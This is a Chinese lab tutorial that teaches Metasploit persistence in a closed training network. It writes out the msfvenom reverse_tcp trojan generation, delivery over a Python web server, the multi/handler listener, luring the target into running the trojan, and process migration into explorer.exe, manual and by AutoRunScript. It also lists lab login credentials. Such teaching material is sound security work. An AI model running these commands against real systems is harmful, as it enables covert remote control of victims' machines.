---
title: "使用 Metasploit 维持权限"
date: 2026-03-08T09:00:00+08:00
categories: ["网络攻防"]
tags: ["网络攻防", "权限维持", "C2框架"]
description: "通过学习Metasploit工具实现利用Metasploit维持权限。"
---

## 【实验目的】

通过学习Metasploit工具实现利用Metasploit维持权限。

## 【知识点】

Metasploit。

## 【实验原理】

Metasploit框架是一套针对远程主机进行开发和执行“exploit代码”的工具。在网络安全的行业内可谓是人人皆知，在免杀方面与Cobalt Strike相差无几。本实验主要以msfvenom为主通过其经典的免杀方式进行介绍，msfvenom是msfpayload和msfencode的结合体，可利用msfvenom生成木马程序，并在目标机上执行，在本地监听上线。
Metasploit自带的后门有两种方式启动，一种是通过启动项启动（persistence），另一种是通过服务启动（metsvc）。另外还可以通过persistence_exe自定义后门文件。

## 【实验设备】

- 主机终端： kali2020主机*1台、windows2008主机*1台。

## 【软件工具】

Metasploit

## 【实验拓扑】

实验拓扑如下图所示。

![使用 Metasploit 维持权限：【实验拓扑】 配图 1](/images/security/sec-c7270b46d946.webp)

## 【实验思路】

1. 使用Metasploit进程注入维持权限。
2. 使用Metasploit通过AutoRunScript维持权限。

## 【实验步骤】

### 1. 使用Metasploit进程注入维持权限

#### （1） 登录拓扑图左侧的攻击端主机，用户名/密码：root/com.1234。右击桌面空白处，单击快捷菜单中Open Terminal Here选项，打开终端，如图所示。执行命令msfvenom -p windows/meterpreter/reverse_tcp lhost=192.168.1.20 lport=4444 -f exe -o shell.exe，使用msfvenom生成shell.exe木马文件，如图所示。

![使用 Metasploit 维持权限：（1） 登录拓扑图左侧的攻击端主机，用户名/密码：root/com.1234。右…](/images/security/sec-6beac2af503f.webp)
![使用 Metasploit 维持权限：（1） 登录拓扑图左侧的攻击端主机，用户名/密码：root/com.1234。右…](/images/security/sec-11b6f5705352.webp)

#### （2） 在木马程序的目录中，使用Python开启一个简单的web服务。执行命令python -m SimpleHTTPServer 8080，开启端口为8080的web服务，如图所示。

![使用 Metasploit 维持权限：（2） 在木马程序的目录中，使用Python开启一个简单的web服务。执行命令p…](/images/security/sec-00e62b0d15d2.webp)

#### （3） 重新打开一个终端，执行命令msfconsole，进入MSF控制台，进行监听，如图所示。执行命令use exploit/multi/handler，加载handler模块。执行命令set payload windows/meterpreter/reverse_tcp，设置payload。执行命令show options，查看需要设置的参数，如图所示，需要设置攻击端的IP、端口号。

![使用 Metasploit 维持权限：（3） 重新打开一个终端，执行命令msfconsole，进入MSF控制台，进行监…](/images/security/sec-9094ebd9d694.webp)
![使用 Metasploit 维持权限：（3） 重新打开一个终端，执行命令msfconsole，进入MSF控制台，进行监…](/images/security/sec-185c40878765.webp)

#### （4） 执行命令set lhost 192.168.1.20、set lport 4444，设置攻击端的IP地址与端口号。再执行命令exploit或者run，开始攻击，如图所示。

![使用 Metasploit 维持权限：（4） 执行命令set lhost 192.168.1.20、set lport…](/images/security/sec-1a6aac61a4f2.webp)

#### （5） 诱骗目标主机下载木马程序。登录拓扑图右侧的目标主机，用户名/密码：Administrator/com.1234。双击桌面左侧的Goole Chrome图标，打开浏览器访问攻击端的web站点192.168.1.20:8080，单击shell.exe，将其下载至本地并运行，如图所示。

![使用 Metasploit 维持权限：（5） 诱骗目标主机下载木马程序。登录拓扑图右侧的目标主机，用户名/密码：Adm…](/images/security/sec-79c68a617523.webp)
![使用 Metasploit 维持权限：（5） 诱骗目标主机下载木马程序。登录拓扑图右侧的目标主机，用户名/密码：Adm…](/images/security/sec-19e0ffb9bb58.webp)
![使用 Metasploit 维持权限：（5） 诱骗目标主机下载木马程序。登录拓扑图右侧的目标主机，用户名/密码：Adm…](/images/security/sec-e408b38b703c.webp)

#### （6） 返回攻击端，看到shell反弹成功，执行命令ifconfig，查看确实为目标主机的IP，如图所示。

![使用 Metasploit 维持权限：（6） 返回攻击端，看到shell反弹成功，执行命令ifconfig，查看确实为…](/images/security/sec-773cc92c8be2.webp)

#### （7） 刚获取的meterpreter shell是极其脆弱和易受攻击的，所以获得此shell后的第一步就是将其迁移，把它与目标主机中一个稳定的进程绑定在一起，而不需要对磁盘进行任何写入操作。

#### （8） 在获取的shell中执行命令ps，查看目标主机正在运行的进程，如图所示。发现explorer.exe进程与shell.exe进程，如图所示，explorer.exe进程是windows程序管理器进程，用于管理Windows图形壳，非常稳定。所以执行命令migrate 1272（1272为该程序对应的PID，值不固定，根据实际情况确定），将shell.exe进程手动迁移到explorer.exe进程中，如图所示。

![使用 Metasploit 维持权限：（8） 在获取的shell中执行命令ps，查看目标主机正在运行的进程，如图所示…](/images/security/sec-f610922c5bda.webp)
![使用 Metasploit 维持权限：（8） 在获取的shell中执行命令ps，查看目标主机正在运行的进程，如图所示…](/images/security/sec-ec0fb8b567ba.webp)
![使用 Metasploit 维持权限：（8） 在获取的shell中执行命令ps，查看目标主机正在运行的进程，如图所示…](/images/security/sec-8af699bdb5a9.webp)

#### （9） 或者执行命令run post/windows/manage/migrate，自行迁移进程。执行命令getpid，查看当前PID，已变为644，如图所示。

![使用 Metasploit 维持权限：（9） 或者执行命令run post/windows/manage/migrat…](/images/security/sec-2f8dcab970a3.webp)

### 2. 使用Metasploit通过AutoRunScript维持权限

#### （1） 为了更完整的做完以下实验，需释放实验环境，让实验环境重置。首先依旧是获取meterpreter shell，但执行过程中有部分设置不一样，此次是通过设置AutoRunScript直接自动迁移进程，达到权限维持的效果。

#### （2） 登录攻击端，打开终端执行命令msfvenom -p windows/meterpreter/reverse_tcp lhost=192.168.1.20 lport=4444 -f exe -o shell.exe，生成shell.exe木马文件。再执行命令python -m SimpleHTTPServer 8080，在木马所在的目录开启一个简单的web服务，如图所示。

![使用 Metasploit 维持权限：（2） 登录攻击端，打开终端执行命令msfvenom -p windows/me…](/images/security/sec-40d06b19b401.webp)

#### （3） 重新打开一个终端，执行命令msfconsole，进入MSF控制台，如图所示。依次执行命令use exploit/multi/handler、set payload windows/meterpreter/reverse_tcp、set lhost 192.168.1.20、set lport 4444，设置攻击模块与参数，再执行命令 set AutoRunScript migrate -n explorer.exe，直接自动迁移shell程序进程，设置完毕后执行命令run，如图所示。

![使用 Metasploit 维持权限：（3） 重新打开一个终端，执行命令msfconsole，进入MSF控制台，如图所…](/images/security/sec-441d7564cb36.webp)
![使用 Metasploit 维持权限：（3） 重新打开一个终端，执行命令msfconsole，进入MSF控制台，如图所…](/images/security/sec-170e092c3d5c.webp)

#### （4） 登录目标主机，打开浏览器，访问攻击端web站点192.168.1.20:8080，下载并运行shell.exe程序，如图所示。返回攻击端，可查看到终端中shell反弹成功，并自动迁移进程，如图所示。

![使用 Metasploit 维持权限：（4） 登录目标主机，打开浏览器，访问攻击端web站点192.168.1.20…](/images/security/sec-feb5d2081136.webp)
![使用 Metasploit 维持权限：（4） 登录目标主机，打开浏览器，访问攻击端web站点192.168.1.20…](/images/security/sec-6d2dedc6c2fa.webp)
